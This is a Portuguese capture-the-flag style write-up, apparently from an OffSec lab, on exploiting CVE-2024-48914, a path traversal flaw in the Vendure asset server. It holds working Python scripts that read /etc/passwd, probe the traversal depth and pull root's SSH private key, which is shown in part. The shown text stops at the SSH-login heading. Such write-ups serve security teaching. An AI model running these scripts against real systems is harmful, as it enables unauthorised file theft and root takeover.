---
tags:
  - offsec
  - path-traversal
  - lfi
  - vendure
  - nodejs
  - cve-2024-48914
  - ssh-privesc
alvo: 192.168.200.181
servico: Vendure e-commerce (Node.js/Express, porta 3000) + OpenSSH (porta 22)
cve: CVE-2024-48914
nivel: Iniciante-Intermediário
status: Comprometido — root obtido
---

# Vendure CVE-2024-48914 — Path Traversal → Root SSH

> **Alvo:** 192.168.200.181
> **CVE:** CVE-2024-48914 — Arbitrary File Read via asset server path traversal
> **Plataforma:** OffSec Cyber Range
> **Resultado final:** shell como `root`, flag `f262bc76c3f83dd3ec545f80f9968080`

📂 **Exploit/payload e wordlists criados nesta exploração** estão em [`Artefatos/`](Artefatos/) (`exploit_cve-2024-48914_find_depth.py`, `exploit_cve-2024-48914_dump_ssh_key.py`).

---

## Índice

1. [Como pensar — mapa mental da exploração](#1-como-pensar--mapa-mental-da-exploração)
2. [Pré-requisitos](#2-pré-requisitos)
3. [Conceito da vulnerabilidade — do zero](#3-conceito-da-vulnerabilidade--do-zero)
   - 3.1 [O que é um asset server?](#31-o-que-é-um-asset-server)
   - 3.2 [O que é path traversal?](#32-o-que-é-path-traversal)
   - 3.3 [O bug específico no Vendure](#33-o-bug-específico-no-vendure)
   - 3.4 [Por que o curl e o Python padrão não funcionam](#34-por-que-o-curl-e-o-python-padrão-não-funcionam)
4. [Fase 1 — Reconhecimento de portas](#4-fase-1--reconhecimento-de-portas)
   - 4.1 [Scan rápido — descoberta de portas abertas](#41-scan-rápido--descoberta-de-portas-abertas)
   - 4.2 [Scan detalhado — versões e scripts NSE](#42-scan-detalhado--versões-e-scripts-nse)
5. [Fase 2 — Enumeração web](#5-fase-2--enumeração-web)
   - 5.1 [Cabeçalhos HTTP e fingerprint](#51-cabeçalhos-http-e-fingerprint)
   - 5.2 [Identificando os endpoints do Vendure](#52-identificando-os-endpoints-do-vendure)
   - 5.3 [Identificando a versão do Vendure](#53-identificando-a-versão-do-vendure)
6. [Fase 3 — Pesquisa do exploit](#6-fase-3--pesquisa-do-exploit)
   - 6.1 [Busca por CVEs no GitHub](#61-busca-por-cves-no-github)
   - 6.2 [Lendo o PoC e entendendo o mecanismo](#62-lendo-o-poc-e-entendendo-o-mecanismo)
7. [Fase 4 — Exploração do path traversal](#7-fase-4--exploração-do-path-traversal)
   - 7.1 [Por que as tentativas iniciais com curl falharam](#71-por-que-as-tentativas-iniciais-com-curl-falharam)
   - 7.2 [O truque dos prepared requests](#72-o-truque-dos-prepared-requests)
   - 7.3 [Encontrando a profundidade correta do traversal](#73-encontrando-a-profundidade-correta-do-traversal)
   - 7.4 [Exfiltrando a chave SSH do root](#74-exfiltrando-a-chave-ssh-do-root)
8. [Fase 5 — Acesso root via SSH](#8-fase-5--acesso-root-via-ssh)
9. [Flag](#9-flag)
10. [Causa-raiz e correção](#10-causa-raiz-e-correção)
11. [Glossário](#11-glossário)
12. [Checklist — o que sempre observar neste tipo de alvo](#12-checklist--o-que-sempre-observar-neste-tipo-de-alvo)

---

## 1. Como pensar — mapa mental da exploração

Antes de qualquer comando, é fundamental ter o mapa mental do que vai acontecer. Isso evita que você saia rodando ferramentas sem saber para quê.

```
RECONHECIMENTO
    nmap: portas 22 (SSH) e 3000 (Node.js/Vendure)
          |
          v
ENUMERAÇÃO WEB
    curl -sI → Express + Vendure confirmado
    GET /admin/  → painel admin responde
    GET /assets/ → asset server ativo (resposta diferente do 404 padrão)
          |
          v
IDENTIFICAÇÃO DO SOFTWARE E VERSÃO
    GET /assets/../../package.json → versão 3.0.4 do Vendure confirmada
          |
          v
PESQUISA DE CVE
    GitHub API: CVE-2024-48914 → PoC disponível (EQSTLab)
    Referência: https://github.com/vendure-ecommerce/vendure/security/advisories/GHSA-r9mq-3c9r-fmjq
    Mecanismo: path traversal via prepared request Python sem normalização
          |
          v
EXPLORAÇÃO
    GET /assets/../../../../etc/passwd → leitura arbitrária confirmada
    GET /assets/../../../../root/.ssh/id_rsa → chave privada SSH do root
          |
          v
ROOT VIA SSH
    ssh -i /tmp/root_id_rsa root@192.168.200.181
    → uid=0(root)
    → cat /root/proof.txt → flag
```

A cadeia é simples: **identificar o Vendure → descobrir versão → CVE de leitura arbitrária → ler chave SSH → logar como root**. Não há necessidade de RCE nem escalação de privilégio convencional. O acesso root já vem do arquivo lido.

---

## 2. Pré-requisitos

| Ferramenta | Versão mínima | Para que serve neste lab |
|------------|---------------|--------------------------|
| `nmap` | qualquer | Descoberta de portas e versões |
| `curl` | qualquer | Requisições HTTP manuais e fingerprint |
| `python3` | 3.6+ | Enviar a requisição de exploração sem normalização de URL |
| `pip3` + `requests` | qualquer | Biblioteca HTTP para o exploit |
| `ssh` | qualquer | Autenticar como root com a chave privada exfiltrada |

**Valores deste lab (substituir pelo seu ambiente):**

| Variável | Valor real usado |
|----------|-----------------|
| IP do alvo | `192.168.200.181` |
| IP do atacante | Verificar com `ip addr show tun0 \| grep "inet "` |
| Porta do Vendure | `3000` |
| Porta do SSH | `22` |

**Instalar dependência Python (se necessário):**

```bash
pip3 install requests --break-system-packages
```

> `--break-system-packages` é necessário no Kali moderno (2024+) porque o sistema gerencia os pacotes Python pelo `apt`. Sem essa flag o pip se recusa a instalar.

---

## 3. Conceito da vulnerabilidade — do zero

### 3.1 O que é um asset server?

Aplicações web modernas precisam servir arquivos estáticos: imagens de produto, PDFs, logotipos, etc. Em vez de colocar esses arquivos no diretório público do servidor web, frameworks como o Vendure criam um **asset server** — um endpoint dedicado que recebe uma requisição HTTP e devolve o arquivo correspondente.

No Vendure, esse endpoint fica em `/assets/`. Quando você faz `GET /assets/produto-camiseta.jpg`, o servidor:

1. Pega o path `/produto-camiseta.jpg` da URL
2. Concatena com o diretório onde os assets estão armazenados no disco (ex: `/app/static-assets/`)
3. Abre o arquivo em disco e devolve o conteúdo

O resultado final é que o servidor lê `/app/static-assets/produto-camiseta.jpg` e devolve para o navegador.

### 3.2 O que é path traversal?

**Analogia:** imagine uma biblioteca onde o atendente busca livros por nome. Você pede "Harry Potter", ele vai na estante de ficção. Mas e se você pedisse "../../Almoxarifado/dinheiro"? Se o atendente não verificar que o nome do livro contém `..` (que significa "voltar um diretório"), ele vai literalmente andar para trás nas estantes até achar outro corredor e buscar o que estiver lá.

Path traversal é exatamente isso em termos de filesystem:

```
Requisição normal:
  GET /assets/foto.jpg
  Servidor lê: /app/static-assets/foto.jpg  ✅

Requisição maliciosa:
  GET /assets/../../../../etc/passwd
  Servidor deveria ler: /app/static-assets/../../../../etc/passwd
                          = /etc/passwd  ❌ NUNCA DEVERIA ACONTECER
```

Os `..` são o operador de "voltar um nível no diretório" em sistemas Unix. Quatro `../` a partir de `/app/static-assets/` chegam em `/` (a raiz do sistema), e de lá `etc/passwd` leva ao arquivo de senhas do Linux.

### 3.3 O bug específico no Vendure

O código vulnerável está em `packages/asset-server-plugin/src/plugin.ts` do Vendure ≤ 3.0.4. O trecho relevante é:

```typescript
const decodedReqPath = decodeURIComponent(req.path);
if (imageParamsString !== '') {
    const imageParamHash = this.md5(imageParamsString);
    return path.join(this.cacheDir, this.addSuffix(decodedReqPath, imageParamHash, imageFormat));
} else {
    return decodedReqPath;  // ← AQUI ESTÁ O PROBLEMA
}
```

**O que esse código faz:**

- `req.path` é o caminho da URL após `/assets/`. Para `GET /assets/foto.jpg`, `req.path` = `/foto.jpg`
- `decodeURIComponent(req.path)` decodifica caracteres URL-encoded (ex: `%2f` → `/`, `%2e` → `.`)
- Se a requisição não tem parâmetros de imagem (ex: `?preset=thumb`), o código retorna `decodedReqPath` diretamente, sem nenhuma validação ou normalização
- Esse valor retornado é usado para abrir o arquivo no disco

**O bug:** quando `req.path` contém `/../etc/passwd`, após `decodeURIComponent` temos `/../etc/passwd`. No filesystem, `/../` é equivalente a `/` (você não pode ir acima da raiz), então o arquivo aberto é `/etc/passwd`. O servidor leu um arquivo totalmente fora do diretório de assets!

**Versões afetadas:** Vendure ≤ 3.0.4 e ≤ 2.3.2
**Versões corrigidas:** 3.0.5 e 2.3.3 (adicionaram `path.normalize` + validação do prefixo)

Referência oficial: https://github.com/vendure-ecommerce/vendure/security/advisories/GHSA-r9mq-3c9r-fmjq

### 3.4 Por que o curl e o Python padrão não funcionam

Este é o ponto mais importante e onde a maioria das pessoas trava.

**Problema com o curl:**

Quando você digita `curl http://192.168.200.181:3000/assets/../../../etc/passwd`, o curl **normaliza a URL antes de enviá-la**. Ele resolve os `..` e envia para o servidor `GET /etc/passwd HTTP/1.1` — que não existe nessa rota e retorna 404.

O flag `--path-as-is` deveria impedir isso, mas o curl tem comportamento inconsistente na normalização de paths com `../` em algumas versões.

**Problema com o Python `requests` padrão:**

```python
import requests
# ISSO NÃO FUNCIONA:
r = requests.get('http://192.168.200.181:3000/assets/../../../etc/passwd')
# O requests normaliza a URL internamente para /etc/passwd, que não existe na rota /assets/
```

A biblioteca `requests` usa a função `requote_uri()` que remove os `..` antes de enviar.

**A solução — Prepared Requests:**

A biblioteca `requests` tem um mecanismo chamado "prepared request" que permite montar uma requisição HTTP em baixo nível, sem passar pelas validações automáticas. O truque é **escrever a URL diretamente no atributo `prep.url`** após a preparação, sobrescrevendo qualquer normalização que tenha ocorrido:

```python
import requests

url = 'http://192.168.200.181:3000/assets/../../../etc/passwd'
s = requests.Session()
req = requests.Request(method='GET', url=url)
prep = req.prepare()   # ← aqui o requests ainda normalizaria
prep.url = url         # ← mas aqui sobrescrevemos com a URL original, sem normalização
response = s.send(prep, verify=False)
```

A linha `prep.url = url` é o coração do exploit. Ela faz com que a URL seja enviada literalmente ao servidor, com os `..` intactos. O servidor Node.js recebe `/assets/../../../etc/passwd` e processa o path traversal sem perceber.

---

## 4. Fase 1 — Reconhecimento de portas

### 4.1 Scan rápido — descoberta de portas abertas

**Objetivo:** saber quais portas TCP estão abertas no alvo antes de gastar tempo em detalhes. O alvo pode ter dezenas de serviços; queremos um mapa rápido de toda a superfície antes de aprofundar.

🖥️ **Na interface (terminal do Kali):**
```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.200.181
```

🤖 **Como foi executado (idêntico — este é um comando de terminal puro):**
```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.200.181
```

| Parâmetro | O que faz | Por que usamos aqui |
|-----------|-----------|---------------------|
| `-p-` | Escaneia todas as 65535 portas TCP | Por padrão o nmap escaneia só as 1000 mais comuns — serviços em portas altas (como o Vendure em 3000) seriam ignorados |
| `--open` | Mostra apenas portas abertas | Filtra o ruído de portas fechadas e filtradas |
| `-T5` | Modo de temporização agressivo | Maximiza velocidade; aceitável em labs onde não há IDS |
| `--min-rate=5000` | Mínimo de 5000 pacotes por segundo | Garante velocidade mesmo se `-T5` não for suficiente |
| `-Pn` | Não faz ping antes do scan | Muitos servidores bloqueiam ICMP; sem `-Pn` o nmap desistiria do host |
| `-n` | Não resolve nomes DNS | Elimina atrasos de lookup DNS em ambiente de lab |
| `192.168.200.181` | IP do alvo | Valor real obtido do enunciado do lab |

**Saída real obtida:**

```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-07-21 19:48 -0400
Nmap scan report for 192.168.200.181
Host is up (0.15s latency).
Not shown: 65493 closed tcp ports (reset), 40 filtered tcp ports (no-response)
PORT     STATE SERVICE
22/tcp   open  ssh
3000/tcp open  ppp

Nmap done: 1 IP address (1 host up) scanned in 14.77 seconds
```

**O que observar:** duas portas abertas — `22` (SSH, sempre presente) e `3000`. A porta 3000 identificada como `ppp` é apenas um label padrão do nmap para portas não reconhecidas em seu banco de dados; em aplicações web modernas, 3000 é a porta padrão do Node.js. Isso já sugere um servidor JavaScript.

**Decisão tomada:** com as portas 22 e 3000 identificadas, passamos para o scan detalhado apenas nessas duas portas.

---

### 4.2 Scan detalhado — versões e scripts NSE

**Objetivo:** identificar versões exatas dos serviços. A versão é o que leva ao CVE correto. Um OpenSSH 9.x tem vulnerabilidades diferentes de um 7.x; um Node.js identificado como Express pode ser qualquer framework — precisamos confirmar o que é.

🖥️ **No terminal do Kali:**
```bash
nmap -p22,3000 -sC -sV -oN /tmp/nmap_192.168.200.181.txt 192.168.200.181
```

| Parâmetro | O que faz | Por que usamos aqui |
|-----------|-----------|---------------------|
| `-p22,3000` | Escaneia apenas as portas 22 e 3000 | Valores reais encontrados na etapa anterior — mais rápido do que varrer tudo de novo |
| `-sC` | Roda os scripts NSE padrão (default scripts) | Scripts como `http-title`, `http-server-header` e `ssh-hostkey` revelam detalhes do serviço sem interação manual |
| `-sV` | Detecta versão dos serviços | Obtém a string de versão exata que comparamos com advisories de CVE |
| `-oN /tmp/nmap_192.168.200.181.txt` | Salva a saída no formato normal em arquivo | Permite revisitar os resultados sem reescanear; `-oN` = "output Normal" (legível por humano) |
| `192.168.200.181` | IP do alvo | IP real da máquina do lab |

**Saída real obtida:**

```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-07-21 19:49 -0400
Nmap scan report for 192.168.200.181
Host is up (0.22s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.14 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 fb:7c:e4:56:d6:9e:16:75:6d:47:93:0a:f8:7c:91:78 (ECDSA)
|_  256 a1:50:3a:0e:e3:f8:d2:81:0a:58:b1:e6:85:8a:9b:2c (ED25519)
3000/tcp open  http    Node.js Express framework
|_http-title: Site doesn't have a title (application/json; charset=utf-8).
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**O que observar:**

- **Porta 22:** OpenSSH 9.6p1 em Ubuntu — versão recente, sem CVEs críticos conhecidos. O vetor SSH por força bruta está descartado.
- **Porta 3000:** **Node.js Express framework** — confirmação de que é um servidor JavaScript com Express. A resposta padrão `application/json` indica uma API. O `http-title` vazio sugere que não há uma página HTML principal — é uma API sem frontend próprio nessa porta, ou o frontend está em uma sub-rota.

**Decisão tomada:** o servidor é Node.js/Express na porta 3000. Próximo passo: fingerprint do framework web para identificar o produto específico.

---

## 5. Fase 2 — Enumeração web

### 5.1 Cabeçalhos HTTP e fingerprint

**Objetivo:** entender o que o servidor diz sobre si mesmo antes de qualquer interação aprofundada. Cabeçalhos HTTP frequentemente revelam o framework, linguagem e até versão do produto.

🖥️ **No Firefox:** abrir `http://192.168.200.181:3000` e usar DevTools (F12) → aba Network → inspecionar os response headers da requisição inicial.

🤖 **No terminal:**
```bash
curl -sI http://192.168.200.181:3000 | grep -iE "server|x-powered|location|set-cookie|content-type"
```

| Parâmetro | O que faz | Por que usamos aqui |
|-----------|-----------|---------------------|
| `-s` | Modo silencioso (silent) — suprime a barra de progresso | Deixa a saída limpa para leitura |
| `-I` | Faz uma requisição HEAD em vez de GET | Pede apenas os cabeçalhos, sem baixar o corpo da resposta |
| `\|` | Pipe — passa a saída do `curl` como entrada para o `grep` | Filtra só as linhas relevantes em vez de mostrar todos os cabeçalhos |
| `grep -iE` | `-i` = case-insensitive; `-E` = expressão regular estendida | Busca por vários padrões de uma vez sem se preocupar com maiúsculas |
| `"server\|x-powered\|..."` | Lista de padrões separados por `\|` dentro do grep `-E` | Captura só os cabeçalhos que identificam tecnologias |

**Saída real obtida:**

```
X-Powered-By: Express
Content-Type: application/json; charset=utf-8
```

**O que observar:** `X-Powered-By: Express` confirma o framework Node.js. A resposta da raiz `/` é JSON — a aplicação tem uma API REST ou GraphQL.

**Decisão tomada:** é uma aplicação Express/Node.js. Precisamos encontrar o produto específico. A próxima hipótese é Vendure (dado o contexto do lab), mas vamos confirmar checando endpoints característicos.

---

### 5.2 Identificando os endpoints do Vendure

**Objetivo:** confirmar se é o Vendure especificamente. Cada CMS/framework tem endpoints característicos que o identificam mesmo sem banner de versão explícito.

**Hipótese:** o enunciado menciona Vendure. O Vendure tem três endpoints padrão: `/admin/` (painel de administração), `/admin-api` (GraphQL API de admin) e `/shop-api` (GraphQL API de loja). Se eles existem, é Vendure.

🖥️ **No Firefox:** abrir as URLs abaixo em abas separadas.

🤖 **No terminal:**
```bash
curl -s http://192.168.200.181:3000/admin && curl -s http://192.168.200.181:3000/admin-api && curl -s http://192.168.200.181:3000/shop-api | head -3
```

| Parte do comando | O que faz |
|-----------------|-----------|
| `curl -s` | Requisição GET silenciosa |
| `&&` | Executa o próximo comando somente se o anterior retornar código de saída 0 (sucesso) |
| `head -3` | Mostra apenas as 3 primeiras linhas da saída do último curl |

**Saída real obtida:**

```
<!DOCTYPE html>...</html>      ← /admin redireciona para /admin/ (saída truncada — o HTML real tem ~616 bytes)
{"errors":[{"message":"GraphQL operations must contain a non-empty `query`..."}]}   ← /admin-api respondeu (saída truncada — mensagem de erro GraphQL completa)
{"errors":[{"message":"GraphQL operations must contain a non-empty `query`..."}]}   ← /shop-api respondeu (saída truncada — idêntica à anterior)
```

**O que observar:** os três endpoints característicos do Vendure responderam. Os erros GraphQL em `/admin-api` e `/shop-api` são esperados — o Vendure usa GraphQL e esses endpoints recusam requisições GET sem query válida. O importante é que **responderam com código 400** (erro de aplicação), não 404 (não encontrado). Isso confirma que as rotas existem.

---

### 5.3 Identificando a versão do Vendure

**Objetivo:** saber a versão exata para mapear CVEs. Uma versão desconhecida força um scan de diretórios; uma versão conhecida leva direto ao CVE.

**Hipótese:** O Vendure armazena os assets em um subdiretório. Se o asset server está ativo, podemos tentar ler o `package.json` do projeto (que fica no diretório pai dos assets) para obter a versão sem autenticação.

**Raciocínio:** todo projeto Node.js tem um `package.json` na raiz. Se o asset server serve arquivos de `/app/vendure/assets/`, o `package.json` fica em `/app/vendure/package.json`. Com um nível de path traversal (`../`), chegamos lá.

🖥️ **No Firefox:** não é possível enviar `../` na URL pelo Firefox — ele normaliza antes de enviar. Use o terminal.

🤖 **No terminal** — usando o truque de prepared request (explicado em detalhe na Seção 7.2):
```bash
python3 -c "
import requests
requests.packages.urllib3.disable_warnings()
url = 'http://192.168.200.181:3000/assets/../package.json'
s = requests.Session()
req = requests.Request(method='GET', url=url)
prep = req.prepare()
prep.url = url
r = s.send(prep, verify=False)
print(r.status_code, r.text[:300])
"
```

**Saída real obtida:**

```
200 {
  "name": "vendure",
  "version": "0.1.0",
  "private": true,
  ...
  "dependencies": {
    "@vendure/admin-ui-plugin": "3.0.4",
    "@vendure/asset-server-plugin": "3.0.4",
    "@vendure/core": "3.0.4",
    ...
  }
}
```

**O que observar:** a versão `3.0.4` do `@vendure/asset-server-plugin` está exposta. Importante: o campo `"version": "0.1.0"` é a versão do projeto customizado do cliente, não do Vendure em si. A versão do Vendure está nos pacotes nas `dependencies` — e todos apontam para `3.0.4`.

**Decisão tomada:** Vendure 3.0.4 confirmado. Próximo passo: buscar CVEs para essa versão específica.

---

## 6. Fase 3 — Pesquisa do exploit

### 6.1 Busca por CVEs no GitHub

**Objetivo:** encontrar um PoC (Proof of Concept) funcional para CVE-2024-48914. O Exploit-DB frequentemente não tem CVEs recentes (2023+). O GitHub é a fonte primária para CVEs modernos.

**Hipótese:** o enunciado menciona CVE-2024-48914. Vamos buscar na API pública do GitHub sem precisar de autenticação.

🤖 **No terminal:**
```bash
curl -s "https://api.github.com/search/repositories?q=CVE-2024-48914+vendure&sort=stars&order=desc" | python3 -c "import sys,json; [print(r['html_url'], r['stargazers_count'], 'stars') for r in json.load(sys.stdin)['items'][:10]]"
```

| Parte do comando | O que faz |
|-----------------|-----------|
| `curl -s "URL"` | Faz GET na API do GitHub sem barra de progresso |
| `\|` | Passa o JSON da resposta para o Python processar |
| `python3 -c "..."` | Executa código Python inline (argumento `-c` = "command") |
| `json.load(sys.stdin)` | Lê o JSON que veio do pipe e converte para objeto Python |
| `['items'][:10]` | Pega os primeiros 10 resultados da lista `items` do JSON |
| `r['html_url'], r['stargazers_count']` | Extrai URL do repositório e número de estrelas de cada resultado |

**Saída real obtida:**

```
https://github.com/EQSTLab/CVE-2024-48914 5 stars
```

**O que observar:** um repositório com 5 estrelas — não é um número alto, mas é o único resultado. Repositórios com mais estrelas tendem a ser mais testados e confiáveis. 5 estrelas para um CVE de nicho como esse é suficiente para investigar.

---

### 6.2 Lendo o PoC e entendendo o mecanismo

**Objetivo:** antes de executar qualquer exploit desconhecido, lê-lo completamente. Isso serve para: (1) entender se ele faz o que precisamos, (2) identificar se precisa de modificações, (3) garantir que não tem código malicioso.

🤖 **No terminal:**
```bash
curl -s "https://raw.githubusercontent.com/EQSTLab/CVE-2024-48914/main/CVE-2024-48914.py"
```

O código central do exploit (extraído do PoC):

```python
def readFile(self) -> None:
    url = f"{self.url}/assets/../{self.file}"
    s = requests.Session()
    req = requests.Request(method='GET', url=url)
    prep = req.prepare()
    prep.url = url           # ← O TRUQUE PRINCIPAL
    response = s.send(prep, verify=False)
    if response.status_code == 200:
        print(f"[+] File Found!\n{self.file}:")
        print(f"{response.text}")
    else:
        print(f"[-] Failed to exploit...")
```

**O que observar e entender:**

O comentário no README do PoC explica precisamente o problema:

> "When using python requests module the `'../'` it stripped from the urlpath. If you use 'prepared requests' like below, you can use python requests module without the `'../'` stripping from the urlpath."

**Formato da URL maliciosa:** `http://IP:3000/assets/../<arquivo>`

O `../` entre `/assets/` e o nome do arquivo é o que cria o path traversal. O servidor Vendure, ao receber `/assets/../etc/passwd`, processa o path e acaba lendo `/etc/passwd`.

**Por que o PoC usa `self.file` como caminho relativo:**

O parâmetro `--file` do PoC aceita caminhos como `etc/passwd` ou `../../../root/.ssh/id_rsa`. O prefixo `assets/../` já está hardcoded no método. Então:
- `--file etc/passwd` → URL: `/assets/../etc/passwd` → arquivo: `/etc/passwd`
- `--file ../../../root/.ssh/id_rsa` → URL: `/assets/../../../../root/.ssh/id_rsa` → arquivo: `/root/.ssh/id_rsa`

---

## 7. Fase 4 — Exploração do path traversal

### 7.1 Por que as tentativas iniciais com curl falharam

Antes de chegar no exploit que funcionou, houve tentativas que falharam. Documentar isso é importante para entender **quando e por que** cada abordagem é inadequada.

**Tentativa 1 — curl simples:**
```bash
curl -s "http://192.168.200.181:3000/assets/../../../etc/passwd"
```

**Saída obtida:** `Resource not found`

**Por quê falhou:** o curl normalizou `/../` para nada antes de enviar. O servidor recebeu `GET /etc/passwd`, que não é uma rota existente no Vendure (só `/assets/` é gerenciado pelo asset plugin).

**Tentativa 2 — curl com `--path-as-is`:**
```bash
curl --path-as-is -s "http://192.168.200.181:3000/assets/../../../etc/passwd"
```

**Saída obtida:** `Resource not found`

**Por quê falhou:** `--path-as-is` impede a normalização do curl, mas ainda há inconsistências de comportamento com alguns padrões de URL em versões recentes. Além disso, mesmo quando enviada com `../` literais, o problema pode estar em como o Express interpreta certos padrões de path no roteamento.

**Tentativa 3 — URL encoding dos pontos (`%2e%2e`):**
```python
url = 'http://192.168.200.181:3000/assets/%2e%2e/etc/passwd'
```

**Saída obtida:** `Resource not found`

**Por quê falhou:** o Express decodifica `%2e%2e` para `..` durante o roteamento e normaliza o path antes de chamar o middleware. Então `/assets/%2e%2e/etc/passwd` vira `/etc/passwd` no roteador, que não tem handler e retorna 404 do Express padrão (não o "Resource not found" do asset plugin).

**Hipótese revista:** a leitura do PoC mostrou que o truque não é no encoding, mas em **enviar a URL literalmente ao servidor sem que nenhuma biblioteca a normalize**. A solução é `prep.url = url` no Python.

---

### 7.2 O truque dos prepared requests

**Objetivo:** enviar a URL `/assets/../../../etc/passwd` literalmente ao servidor sem que o Python a normalize.

🖥️ **No terminal do Kali** — criar e rodar o script:

```bash
python3 << 'EOF'
import requests
requests.packages.urllib3.disable_warnings()

def explorar(url_alvo, caminho_arquivo):
    url = f'{url_alvo}/assets/../{caminho_arquivo}'
    s = requests.Session()
    req = requests.Request(method='GET', url=url)
    prep = req.prepare()
    prep.url = url                          # sobrescreve sem normalizar
    response = s.send(prep, verify=False)
    return response.status_code, response.text

# Teste de confirmação com /etc/passwd
codigo, conteudo = explorar('http://192.168.200.181:3000', '../../../etc/passwd')
print(f'HTTP {codigo}')
print(conteudo[:300])
EOF
```

**Explicação linha a linha do script:**

| Linha | O que faz |
|-------|-----------|
| `import requests` | Importa a biblioteca HTTP |
| `requests.packages.urllib3.disable_warnings()` | Suprime avisos de SSL inválido (o lab usa HTTP, mas boa prática incluir) |
| `url = f'{url_alvo}/assets/../{caminho_arquivo}'` | Monta a URL com o path traversal literal — o `../` está explícito |
| `s = requests.Session()` | Cria uma sessão HTTP (mantém cookies e configurações entre requisições) |
| `req = requests.Request(method='GET', url=url)` | Cria um objeto de requisição não-enviado |
| `prep = req.prepare()` | Prepara a requisição (aqui o requests normalizaria a URL internamente) |
| `prep.url = url` | **CHAVE:** sobrescreve a URL preparada com a original, desfazendo a normalização |
| `response = s.send(prep, verify=False)` | Envia a requisição HTTP; `verify=False` aceita certificados SSL inválidos |

**Saída real obtida:**

```
HTTP 200
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
...
```

**Confirmação:** o path traversal funciona. Conseguimos ler `/etc/passwd` sem autenticação. O próximo objetivo é a chave SSH privada do root.

---

### 7.3 Encontrando a profundidade correta do traversal

**Objetivo:** determinar quantos `../` são necessários para chegar até `/root/.ssh/id_rsa`.

**Problema:** o asset server do Vendure guarda os arquivos em algum subdiretório do servidor (ex: `/app/vendure/static-assets/`). Cada nível de diretório entre a raiz `/` e o diretório dos assets exige um `../` a mais no traversal.

**Abordagem sistemática:** testar de 1 a 7 níveis automaticamente e observar quando `/etc/passwd` retorna HTTP 200.

🤖 **No terminal:**

```bash
python3 << 'EOF'
import requests
requests.packages.urllib3.disable_warnings()

def ler_arquivo(base_url, file_path):
    url = f'{base_url}/assets/../{file_path}'
    s = requests.Session()
    req = requests.Request(method='GET', url=url)
    prep = req.prepare()
    prep.url = url
    r = s.send(prep, verify=False)
    return r.status_code, r.text

base = 'http://192.168.200.181:3000'

for depth in range(1, 8):
    prefix = '../' * depth      # repete '../' exatamente `depth` vezes
    code, content = ler_arquivo(base, prefix + 'etc/passwd')
    print(f'depth={depth}  ({depth} níveis de ../)  → HTTP {code}')
    if code == 200:
        print(f'[+] Traversal funcionou com depth={depth}!')
        print(content[:200])
        break
EOF
```

| Parte do script | O que faz |
|----------------|-----------|
| `for depth in range(1, 8)` | Itera depth de 1 até 7 (o `range` não inclui o 8) |
| `prefix = '../' * depth` | Multiplica a string `'../'` por `depth` — ex: depth=3 → `'../../../'` |
| `prefix + 'etc/passwd'` | Concatena o prefixo com o arquivo alvo |
| `f'{base_url}/assets/../{file_path}'` | A URL final fica: `/assets/../../../etc/passwd` para depth=3 (porque já tem um `../` fixo + mais `depth` dos `../` do prefix) |

**Saída real obtida:**

```
depth=1  (1 nível de ../)  → HTTP 404
depth=2  (2 níveis de ../)  → HTTP 404
depth=3  (3 níveis de ../)  → HTTP 200
[+] Traversal funcionou com depth=3!
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
```

**O que observar:** com `depth=3`, a URL enviada é:
```
/assets/../../../../../etc/passwd
         ^fixed ^prefix (3x ../)  ^arquivo
         ../    ../../../
```

Total: 4 `../` no path. Isso significa que o diretório de assets fica 3 níveis abaixo da raiz do filesystem (ex: `/app/vendure/assets/` → 3 níveis: `app`, `vendure`, `assets`). Com 4 `../` saímos completamente para `/` e de lá acessamos `/etc/passwd`.

**Aplicar a mesma profundidade para o arquivo alvo:**

---

### 7.4 Exfiltrando a chave SSH do root

**Objetivo:** ler `/root/.ssh/id_rsa` (chave privada RSA do usuário root) que permitirá login SSH direto como root.

**Por que procurar essa chave?** Se o root tem uma chave SSH configurada e o servidor a expõe via path traversal, podemos autenticar sem saber a senha. É mais confiável do que qualquer outra escalação de privilégio.

**Script de exfiltração:**

```bash
python3 << 'EOF'
import requests
requests.packages.urllib3.disable_warnings()

base = 'http://192.168.200.181:3000'

# Usar depth=3 (confirmado na etapa anterior com /etc/passwd)
url = f'{base}/assets/../../../../../root/.ssh/id_rsa'

s = requests.Session()
req = requests.Request(method='GET', url=url)
prep = req.prepare()
prep.url = url
r = s.send(prep, verify=False)

print(f'HTTP {r.status_code}')

if r.status_code == 200:
    print('[+] Chave SSH do root encontrada!')
    print(r.text)
    with open('/tmp/root_id_rsa', 'w') as f:
        f.write(r.text)
    print('\n[+] Salvo em /tmp/root_id_rsa')
else:
    print('[-] Arquivo não encontrado')
EOF
```

| Linha de destaque | O que faz |
|-------------------|-----------|
| `'../../../../../root/.ssh/id_rsa'` | 4 `../` de prefix (depth=3) + o caminho relativo à raiz |
| `with open('/tmp/root_id_rsa', 'w') as f:` | Abre o arquivo `/tmp/root_id_rsa` para escrita em modo texto; o `with` garante que o arquivo seja fechado mesmo em caso de erro |
| `f.write(r.text)` | Escreve o conteúdo da resposta HTTP (a chave privada) no arquivo |

**Saída real obtida:**

```
HTTP 200
[+] Chave SSH do root encontrada!
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABFwAAAAdzc2gt
cnNhAAAAAwEAAQAAAQEA3yTtT6gPW80+2qu8VNFqsiW1LND7TFGkZyoLeGuTn4pnx7ua
G4VM9zJoIhyj2UQ7A7pkWku2qB...
-----END OPENSSH PRIVATE KEY-----

[+] Salvo em /tmp/root_id_rsa
```

**O que observar:** o cabeçalho `-----BEGIN OPENSSH PRIVATE KEY-----` confirma que é uma chave privada SSH no formato OpenSSH moderno. Esta chave substitui a senha na autenticação SSH — quem tem essa chave pode logar como root sem saber a senha.

---

## 8. Fase 5 — Acesso root via SSH

**Objetivo:** usar a chave privada exfiltrada para autenticar como root via SSH.

🖥️ **No terminal do Kali:**

